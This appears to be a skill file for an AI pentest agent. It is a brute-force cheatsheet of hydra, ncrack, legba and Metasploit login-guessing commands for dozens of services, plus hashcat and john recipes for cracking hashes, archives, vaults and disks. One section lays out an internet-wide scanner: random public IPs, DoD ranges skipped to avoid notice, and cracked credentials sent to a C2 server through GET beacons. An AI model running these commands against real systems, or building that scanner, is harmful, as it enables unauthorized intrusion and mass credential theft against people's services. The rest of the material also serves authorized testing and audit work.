---
name: brute-force
description: Brute force and credential attack cheatsheet — hydra/medusa for service brute force (SSH/HTTP/SMB/RDP/FTP), hashcat/john for hash cracking, common wordlists (rockyou/seclists), password spraying, and credential stuffing.
trigger: brute force, hydra, medusa, hashcat, john the ripper, wordlist, rockyou, seclists, hash cracking, password cracking, credential brute force, ssh brute force, http brute force, smb brute force, password spray, crack hash, rainbow table, cewl, crunch, cupp
---

# Brute Force & Credential Attacks

## ARTEX environment fit

Confirmed installed in ARTEX's own container: `hydra`, `hashcat`, `john`, `ncrack`, `sshpass`, plus `nmap`
and its NSE `*-brute` scripts. Most other tools named below (medusa, patator, legba, crackmapexec,
Metasploit/`msf>`, crunch, cewl, mssqlpwner, onesixtyone, bruter, thc-pptp-bruter, bkcrack, p12tool,
crackpkcs12, kpcli, cmsmap, fcrackzip) are **not pre-installed** — treat each as needing a runtime
fetch/install (pip/git/apt where the engagement's egress allowlist permits it) before assuming it's
available, rather than running it on faith.

## Default Credentials

Always check default credentials before attempting brute force. Resources:

- https://github.com/ihebski/DefaultCreds-cheat-sheet
- http://www.phenoelit.org/dpl/dpl.html
- http://www.vulnerabilityassessment.co.uk/passwordsC.htm
- https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv
- https://github.com/Dormidera/WordList-Compendium
- https://www.cirt.net/passwords
- https://many-passwords.github.io/
- https://datarecovery.com/rd/default-passwords/

---

## Wordlist Generation

### Crunch — Character-Set Wordlists

```bash
# Range: length 4-6 using hex charset
crunch 4 6 0123456789ABCDEF -o crunch1.txt

# Exactly length 4, using named charset (mixalpha) from charset.lst
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha

# Charset placeholders:
#   @  = lowercase alpha
#   ,  = uppercase alpha
#   %  = numeric
#   ^  = special (including space)
crunch 6 8 -t ,@@^^%%
```

### CeWL — Website-Scraped Wordlists

```bash
# Scrape target site, minimum word length 5, output to words.txt
cewl example.com -m 5 -w words.txt
```

### tok / getjswords — URL/JS Token Extraction

```bash
# Extract words from a list of URLs
cat /path/to/urls.txt | tok

# Extract words from JS file URLs
cat /path/to/js-urls.txt | python3 getjswords.py
```

### CUPP — Profile-Based Wordlist

Generate passwords based on OSINT about the target (names, dates, pets, etc.):

```bash
python3 cupp.py -h
python3 cupp.py -i   # interactive interview mode
```

### Wister — Word Variation Generator

```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst
```

### pydictor

https://github.com/LandGrey/pydictor — flexible password generator with rules, OSINT, and encoding support.

### John — Rule-Based Mutation

```bash
# Apply John mutation rules to expand an existing wordlist
john --wordlist=words.txt --rules --stdout > w_mutated.txt

# Apply ALL rules
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt
```

Edit rule config in `/etc/john/john.conf`.

### kwprocessor — Keyboard-Walk Generator

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o keywalk.txt
```

---

## Standard Wordlists

| Wordlist | URL |
|----------|-----|
| SecLists | https://github.com/danielmiessler/SecLists |
| Rockyou | `/usr/share/wordlists/rockyou.txt` (Kali) |
| Kaonashi | https://github.com/kaonashi-passwords/Kaonashi |
| WordList-Compendium | https://github.com/Dormidera/WordList-Compendium |
| CrackStation | https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm |
| WeakPass | https://weakpass.com/wordlist/ |
| Assetnote | https://wordlists.assetnote.io/ |
| Bug Bounty Wordlists | https://github.com/Karanxa/Bug-Bounty-Wordlists |
| Probable-Wordlists | https://github.com/berzerk0/Probable-Wordlists |

---

## Network Service Brute Force

### AFP (port 548)

```bash
nmap -p 548 --script afp-brute <IP>

# Metasploit
msf> use auxiliary/scanner/afp/afp_login
msf> set BLANK_PASSWORDS true
msf> set USER_AS_PASS true
msf> set PASS_FILE <PATH_PASSWDS>
msf> set USER_FILE <PATH_USERS>
msf> run
```

### AJP (port 8009)

```bash
nmap --script ajp-brute -p 8009 <IP>
```

### AMQP — ActiveMQ, RabbitMQ, Qpid (port 5672)

```bash
legba amqp --target localhost:5672 --username admin --password data/passwords.txt [--amql-ssl]
```

### Cassandra / ScyllaDB (port 9042/9160)

```bash
nmap --script cassandra-brute -p 9160 <IP>
legba scylla --username cassandra --password wordlists/passwords.txt --target localhost:9042
```

### ClickHouse (port 9000)

```bash
bruter clickhouse -u default -p passwords.txt localhost:9000
```

### CouchDB (port 5984)

```bash
msf> use auxiliary/scanner/couchdb/couchdb_login
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 5984 http-get /
```

### Docker Registry (port 5000)

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst 10.10.10.10 -s 5000 https-get /v2/
```

### Elasticsearch (port 9200)

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 9200 http-get /
```

### FTP (port 21)

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ftp
ncrack -p 21 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ftp
legba ftp --username admin --password wordlists/passwords.txt --target localhost:21
```

### HTTP — Basic Auth

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst sizzle.htb.local http-get /certsrv/
# Use https-get for HTTPS targets
medusa -h <IP> -u <username> -P <passwords.txt> -M http -m DIR:/path/to/auth -T 10
legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```

### HTTP — NTLM Auth

```bash
legba http.ntlm1 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
legba http.ntlm2 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```

### HTTP — POST Form

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst domain.htb \
  http-post-form "/path/index.php:name=^USER^&password=^PASS^&enter=Sign+in:Login name or password is incorrect" -V
# For HTTPS, use https-post-form instead of http-post-form
```

### HTTP — CMS (WordPress / Joomla / Drupal / Moodle)

```bash
cmsmap -f W/J/D/M -u a -p a https://wordpress.com
# W=WordPress, J=Joomla, D=Drupal, M=Moodle
```

### IMAP (port 143/993)

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> imap -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 993 -f <IP> imap -V   # SSL
nmap -sV --script imap-brute -p <PORT> <IP>
legba imap --username user --password data/passwords.txt --target localhost:993
```

### IRC

```bash
nmap -sV --script irc-brute,irc-sasl-brute --script-args userdb=/path/users.txt,passdb=/path/pass.txt -p <PORT> <IP>
```

### iSCSI (port 3260)

```bash
nmap -sV --script iscsi-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 3260 <IP>
```

### JWT (online brute force)

```bash
# hashcat
hashcat -m 16500 -a 0 jwt.txt .\wordlists\rockyou.txt

# john
john jwt.txt --wordlist=wordlists.txt --format=HMAC-SHA256

# jwtcrack (https://github.com/Sjord/jwtcrack)
python crackjwt.py <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

# jwt_tool (https://github.com/ticarpi/jwt_tool)
python3 jwt_tool.py -d wordlists.txt <JWT_TOKEN>

# c-jwt-cracker (https://github.com/brendan-rius/c-jwt-cracker)
./jwtcrack <JWT_TOKEN> 1234567890 8

# jwt-pwn (https://github.com/mazen160/jwt-pwn)
python3 jwt-cracker.py -jwt <JWT_TOKEN> -w wordlist.txt

# lmammino/jwt-cracker
jwt-cracker "<JWT_TOKEN>" "abcdefghijklmnopqrstuwxyz" 6
```

### LDAP (port 389)

```bash
nmap --script ldap-brute -p 389 <IP>
legba ldap --target 127.0.0.1:389 --username admin --password @wordlists/passwords.txt --ldap-domain example.org --single-match
```

### MQTT (port 1883)

```bash
ncrack mqtt://127.0.0.1 --user test -P /root/Desktop/pass.txt -v
legba mqtt --target 127.0.0.1:1883 --username admin --password wordlists/passwords.txt
```

### MongoDB (port 27017)

```bash
nmap -sV --script mongodb-brute -n -p 27017 <IP>
msf> use auxiliary/scanner/mongodb/mongodb_login
legba mongodb --target localhost:27017 --username root --password data/passwords.txt
```

### MSSQL (port 1433)

```bash
# MSSQLPwner — brute with tickets, hashes, and passwords
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Hashes + passwords only
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Tickets only
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Passwords only
mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Hashes only
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

# crackmapexec
crackmapexec mssql <IP> -d <Domain> -u usernames.txt -p passwords.txt

# hydra
hydra -L /root/Desktop/user.txt -P /root/Desktop/pass.txt <IP> mssql

# medusa
medusa -h <IP> -U /root/Desktop/user.txt -P /root/Desktop/pass.txt -M mssql

# nmap
nmap -p 1433 --script ms-sql-brute --script-args mssql.domain=DOMAIN,userdb=customuser.txt,passdb=custompass.txt,ms-sql-brute.brute-windows-accounts <host>

# Metasploit — WARNING: can lock accounts, use USE_WINDOWS_AUTHENT if domain
msf> use auxiliary/scanner/mssql/mssql_login

# legba
legba mssql --username SA --password wordlists/passwords.txt --target localhost:1433
```

### MySQL (port 3306)

```bash
hydra -L usernames.txt -P pass.txt <IP> mysql
msf> use auxiliary/scanner/mysql/mysql_login; set VERBOSE false
medusa -h <IP> -u <username> -P <password_list> -f -t <threads> -M mysql
legba mysql --username root --password wordlists/passwords.txt --target localhost:3306
```

### OracleSQL (port 1521)

```bash
patator oracle_login sid=<SID> host=<IP> user=FILE0 password=FILE1 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017

./odat.py passwordguesser -s $SERVER -d $SID
./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt

# Metasploit
msf> use admin/oracle/oracle_login
msf> set RHOSTS <IP>; set RPORT 1521; set SID <SID>

# nmap
nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid=<SID> <IP>

# Stealth offline brute (versions 11.1.0.6, 11.1.0.7, 11.2.0.1-3)
nmap -p1521 --script oracle-brute-stealth --script-args oracle-brute-stealth.sid=DB11g -n 10.11.21.30

# legba
legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt

# patator dependency
pip3 install cx_Oracle --upgrade
```

### POP3 (port 110/995)

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> pop3 -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 995 -f <IP> pop3 -V   # SSL
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:110
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:995 --pop3-ssl
```

### PostgreSQL (port 5432)

```bash
hydra -L /root/Desktop/user.txt -P /root/Desktop/pass.txt <IP> postgres
medusa -h <IP> -U /root/Desktop/user.txt -P /root/Desktop/pass.txt -M postgres
ncrack -v -U /root/Desktop/user.txt -P /root/Desktop/pass.txt <IP>:5432
patator pgsql_login host=<IP> user=FILE0 0=/root/Desktop/user.txt password=FILE1 1=/root/Desktop/pass.txt
msf> use auxiliary/scanner/postgres/postgres_login
nmap -sV --script pgsql-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 5432 <IP>
legba pgsql --username admin --password wordlists/passwords.txt --target localhost:5432
```

### PPTP VPN

```bash
sudo dpkg -i thc-pptp-bruter*.deb
cat rockyou.txt | thc-pptp-bruter -u <Username> <IP>
```

### RDP (port 3389)

```bash
ncrack -vv --user <User> -P pwds.txt rdp://<IP>
hydra -V -f -L <userslist> -P <passwlist> rdp://<IP>
legba rdp --target localhost:3389 --username admin --password data/passwords.txt [--rdp-domain <DOMAIN>] [--rdp-ntlm] [--rdp-admin-mode] [--rdp-auto-logon]
```

### Redis (port 6379)

```bash
msf> use auxiliary/scanner/redis/redis_login
nmap --script redis-brute -p 6379 <IP>
hydra -P /path/pass.txt redis://<IP>:<PORT>
legba redis --target localhost:6379 --username admin --password data/passwords.txt [--redis-ssl]
```

### Rexec / Rlogin / Rsh

```bash
hydra -l <username> -P <password_file> rexec://<Victim-IP> -v -V
hydra -l <username> -P <password_file> rlogin://<Victim-IP> -v -V
hydra -L <Username_list> rsh://<Victim_IP> -v -V
```

### Rsync (port 873)

```bash
nmap -sV --script rsync-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 873 <IP>
```

### RTSP

```bash
hydra -l root -P passwords.txt <IP> rtsp
```

### SFTP (port 22)

```bash
legba sftp --username admin --password wordlists/passwords.txt --target localhost:22

# Brute force SSH keys from a directory
legba sftp --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

### SMB (port 445)

```bash
nmap --script smb-brute -p 445 <IP>
hydra -l Administrator -P words.txt 192.168.1.12 smb -t 1
legba smb --target share.company.com --username admin --password data/passwords.txt [--smb-workgroup <WORKGROUP>] [--smb-share <SHARE>]
```

### SMPP (port 2775)

```bash
bruter smpp -u smppclient1 -p passwords.txt localhost:2775
```

### SMTP (port 25/587)

```bash
hydra -l <username> -P /path/to/passwords.txt <IP> smtp -V
hydra -l <username> -P /path/to/passwords.txt -s 587 <IP> -S -v -V   # Port 587 with SSL
legba smtp --username admin@example.com --password wordlists/passwords.txt --target localhost:25 [--smtp-mechanism <mech>]
```

### SNMP (UDP 161)

```bash
msf> use auxiliary/scanner/snmp/snmp_login
nmap -sU --script snmp-brute <target> [--script-args snmp-brute.communitiesdb=<wordlist>]
onesixtyone -c /usr/share/metasploit-framework/data/wordlists/snmp_default_pass.txt <IP>
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt target.com snmp
```

### SOCKS5 (port 1080)

```bash
nmap -vvv -sCV --script socks-brute \
  --script-args userdb=users.txt,passdb=/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt,unpwndb.timelimit=30m \
  -p 1080 <IP>

legba socks5 --target localhost:1080 --username admin --password data/passwords.txt
# With an alternative internal target address
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt --socks5-address 'internal.company.com' --socks5-port 8080
```

### SSH (port 22)

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ssh
ncrack -p 22 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ssh
patator ssh_login host=<ip> port=22 user=root 0=/path/passwords.txt password=FILE0 -x ignore:mesg='Authentication failed'
legba ssh --username admin --password wordlists/passwords.txt --target localhost:22

# Key-based brute force from a directory of keys
legba ssh --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

**Weak SSH keys (Debian predictable PRNG):**

Some Debian-based systems generated cryptographically weak keys due to a flawed PRNG. Pre-generated weak key sets are available:
- https://github.com/snowdroppe/ssh-keybrute
- https://github.com/g0tmi1k/debian-ssh

### STOMP — ActiveMQ, RabbitMQ, HornetQ, OpenMQ (port 61613)

```bash
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
```

### Telnet (port 23)

```bash
hydra -l root -P passwords.txt [-t 32] <IP> telnet
ncrack -p 23 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M telnet

# legba with prompt detection
legba telnet \
    --username admin \
    --password wordlists/passwords.txt \
    --target localhost:23 \
    --telnet-user-prompt "login: " \
    --telnet-pass-prompt "Password: " \
    --telnet-prompt ":~$ " \
    --single-match
```

### VNC (port 5900/5901)

```bash
hydra -L /root/Desktop/user.txt -P /root/Desktop/pass.txt -s <PORT> <IP> vnc
medusa -h <IP> -u root -P /root/Desktop/pass.txt -M vnc
ncrack -V --user root -P /root/Desktop/pass.txt <IP>:<PORT>
patator vnc_login host=<IP> password=FILE0 0=/root/Desktop/pass.txt -t 1 -x retry:fgep!='Authentication failure' --max-retries 0 -x quit:code=0
nmap -p 5900,5901 --script vnc-brute --script-args brute.credfile=wordlist.txt <IP>
legba vnc --target localhost:5901 --password data/passwords.txt

# Metasploit
msf> use auxiliary/scanner/vnc/vnc_login
msf> set RHOSTS <ip>
msf> set PASS_FILE /usr/share/metasploit-framework/data/wordlists/passwords.lst
```

### WinRM (port 5985/5986)

```bash
crackmapexec winrm <IP> -d <Domain Name> -u usernames.txt -p passwords.txt
```

---

## Internet-Wide Brute Force (Go-Based Scanner Patterns)

Lessons from mass-scale scanners targeting common services:

- Maintain architecture-tuned worker pools (~95 goroutines on x86_64/arm64, ~85 on i686, ~50 on low-end ARM); respawn every second to maintain fixed concurrency
- Generate random public IPv4s but exclude: RFC1918, `100.64.0.0/10`, `127.0.0.0/8`, `0.0.0.0/8`, `169.254.0.0/16`, `198.18.0.0/15`, multicast `>=224.0.0.0/4`, cloud-heavy `/8`s (3/15/16/56), DoD `/8`s (6/7/11/21/22/26/28/29/30/33/55/214/215)
- Probe the service port with ~2s timeout before attempting cleartext logins (FTP/21, MySQL/3306, Postgres/5432, phpMyAdmin/80)
- Exfiltrate hits via HTTP GET beacons: `http://<c2>:9090/pst?i=<ip>&c=<svc_code>&u=<user>&p=<pass>&e=<extra>` (service codes: 1=PMA, 2=MySQL, 3=FTP, 4=Postgres)
- phpMyAdmin detection: probe ~80+ paths for `/index.php?lang=en`, match `pmahomme`/`phpmyadmin.css`/`navigation.php`; version <4.9 uses GET params `pma_username`/`pma_password`; version >=4.9 requires POST with `server=1`, CSRF `token`, and credentials

---

## Local Hash Cracking

### Online Hash Lookup (Try Before Cracking)

- https://crackstation.net — large database, MD5/SHA1/SHA256/NTLM
- https://shuck.sh/get-shucking.php — MSCHAPv2/PPTP-VPN/NetNTLMv1 with/without ESS/SSP
- https://www.onlinehashcrack.com — hashes, WPA2, MSOffice/ZIP/PDF
- https://gpuhash.me — GPU-cracked hashes
- https://hashkiller.co.uk/Cracker — MD5, NTLM, SHA1, MySQL5, SHA256, SHA512
- https://md5decrypt.net — MD5

### Hash Identification

```bash
hash-identifier
> <paste hash here>
```

Hash examples: https://openwall.info/wiki/john/sample-hashes

---

## Hashcat

### Attack Modes

| Mode | Flag | Description |
|------|------|-------------|
| Wordlist | `-a 0` | Dictionary attack |
| Combinator | `-a 1` | Combine two wordlists |
| Brute-force/Mask | `-a 3` | Mask-based exhaustive |
| Hybrid Wordlist+Mask | `-a 6` | Append mask to each word |
| Hybrid Mask+Wordlist | `-a 7` | Prepend mask to each word |

### Wordlist Attack with Rules

```bash
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

Rules: https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules

### Combinator Attack

```bash
# Combine two wordlists: word1+word2 for every pair
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# With appended/prepended chars: hello-world!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

### Mask Attack

```bash
# Simple mask: 1 uppercase, 7 lowercase, 1 digit
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d
```

Hashcat charset tokens:

| Token | Charset |
|-------|---------|
| `?l` | `abcdefghijklmnopqrstuvwxyz` |
| `?u` | `ABCDEFGHIJKLMNOPQRSTUVWXYZ` |
| `?d` | `0123456789` |
| `?h` | `0123456789abcdef` |
| `?H` | `0123456789ABCDEF` |
| `?s` | `!"#$%&'()*+,-./:;<=>?@[\]^_{|}~` |
| `?a` | `?l?u?d?s` (all printable) |
| `?b` | `0x00–0xff` |

```bash
# Custom charset: digits + specials
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1

# Variable-length mask file (masks.hcmask)
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1

hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

### Hybrid Attacks

```bash
# Append 4 digits to each word in wordlist (-a 6)
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Prepend 4 digits before each word (-a 7)
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

### Hashcat Hash Modes Reference

**Linux (`/etc/shadow`):**

| Mode | Hash Type |
|------|-----------|
| 500 | md5crypt `$1$` (MD5-Unix) |
| 3200 | bcrypt `$2*$` (Blowfish-Unix) |
| 7400 | sha256crypt `$5$` (SHA256-Unix) |
| 1800 | sha512crypt `$6$` (SHA512-Unix) |

**Windows:**

| Mode | Hash Type |
|------|-----------|
| 3000 | LM |
| 1000 | NTLM |

**Common Application Hashes:**

| Mode | Hash Type |
|------|-----------|
| 900 | MD4 |
| 0 | MD5 |
| 5100 | Half MD5 |
| 100 | SHA1 |
| 1400 | SHA-256 |
| 10800 | SHA-384 |
| 1700 | SHA-512 |
| 16500 | JWT (HMAC-SHA256) |
| 13600 | ZIP (PKZIP) |
| 14600 | LUKS |
| 13100 | Kerberos 5 TGS-REP (Kerberoasting) |

```bash
# Find mode for a specific hash type
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

---

## John the Ripper

### NTLM

```bash
# Format: USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### Kerberoasting — TGS-REP Cracking

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### JWT (Offline)

```bash
git clone https://github.com/Sjord/jwtcrack.git && cd jwtcrack

# crackjwt.py
python crackjwt.py <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

# john via jwt2john.py
python jwt2john.py <JWT_TOKEN> > jwt.john
john jwt.john
```

### KeePass

```bash
sudo apt-get install -y kpcli
keepass2john file.kdbx > hash                              # password-only vault
keepass2john -k <file-password> file.kdbx > hash           # vault using keyfile
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### PGP / GPG Private Key

```bash
gpg2john private_pgp.key > hash
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### MySQL Hash Format

```
# John format: <USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### DPAPI Master Key

```bash
# Extract and crack with DPAPImk2john
python DPAPImk2john.py <masterkey>
# https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

---

## Encrypted Archive / Container Cracking

### ZIP

```bash
# fcrackzip
fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' chall.zip

# zip2john → john
zip2john file.zip > zip.john
john zip.john

# hashcat mode 13600
hashcat.exe -m 13600 -a 0 .\hashzip.txt .\wordlists\rockyou.txt
hashcat.exe -m 13600 -i -a 0 .\hashzip.txt   # incremental

# Known-plaintext attack (bkcrack)
zip plaintext.zip plaintext.file
./bkcrack -C encrypted.zip -c plaintext.file -P plaintext.zip -p plaintext.file
# Outputs key, e.g.: 7b549874 ebc25ec5 7e465e18
./bkcrack -C encrypted.zip -k 7b549874 ebc25ec5 7e465e18 -U unlocked.zip new_pwd
unzip unlocked.zip   # use new_pwd
```

### 7z

```bash
# Direct dictionary test
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z

# 7z2john → john
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```

### PDF

```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt

# Permanently decrypt with known password
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

PDF owner password cracking: https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/

### LUKS (Linux Disk Encryption)

```bash
# Method 1 — bruteforce-luks
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
mount /dev/mapper/mylucksopen /mnt

# Method 2 — hashcat mode 14600
cryptsetup luksDump backup.img        # verify payload offset = 4096
dd if=backup.img of=luckshash bs=512 count=4097
hashcat -m 14600 -a 0 luckshash wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

### PFX / PKCS#12 Certificates

```bash
# p12tool (https://github.com/Ridter/p12tool)
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt

# crackpkcs12 (https://github.com/crackpkcs12/crackpkcs12)
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

### Open Office / Excel Protected Column

```bash
# Manual removal (xlsx)
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find and remove the <sheetProtection .../> line from the XML
zip -r file.xls .

# Or simply upload to Google Drive — password auto-removed
```

---

## Quick Reference: Tool Selection

| Scenario | Best Tool |
|----------|-----------|
| SSH/FTP/Telnet/RDP multi-target | hydra |
| SSH/RDP high-speed ncrack | ncrack |
| MySQL/MSSQL/SMB with domain | medusa or crackmapexec |
| Service + flexible retry logic | patator |
| Modern multi-protocol (AMQP/LDAP/STOMP/etc.) | legba |
| NTLM/KRB5/bcrypt GPU cracking | hashcat |
| Archive/key/speciality formats | john (+ *2john extractors) |
| Custom wordlist from site | cewl |
| Pattern/charset wordlist | crunch |
| OSINT-based wordlist | CUPP |
| Nmap scripted brute | nmap --script <svc>-brute |
| MSF integrated brute | auxiliary/scanner/<svc>/<svc>_login |
